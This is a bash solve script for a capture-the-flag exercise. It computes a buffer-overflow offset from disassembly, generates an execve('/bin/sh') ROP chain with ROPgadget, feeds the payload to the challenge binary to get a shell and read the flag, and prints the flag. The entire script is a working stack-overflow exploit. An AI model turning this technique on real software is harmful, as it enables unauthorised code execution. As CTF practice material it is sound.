#!/usr/bin/env bash
# 06 ROP chain from a Kali terminal: ROPgadget --ropchain writes an execve("/bin/sh") chain for static binaries.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/06
file ./chall | cut -d, -f1-2
off=$(( $(objdump -d -M intel ./chall | awk '/<vuln>:/,/^$/' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2) + 8 ))
echo "[*] offset $off; generating the chain"
ROPgadget --binary ./chall --ropchain 2>/dev/null | sed -n '/from struct import pack/,$p' > /tmp/chain06.py
echo "    $(grep -c 'p += ' /tmp/chain06.py) gadgets/values in the generated chain"
echo "import sys; sys.stdout.buffer.write(b'A'*$off + p)" >> /tmp/chain06.py
python3 /tmp/chain06.py > /tmp/pay06
( cat /tmp/pay06; sleep 0.5; echo 'cat flag.txt; exit' ) | ./chall | tee /tmp/o06 | tail -2
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o06 | head -1)"
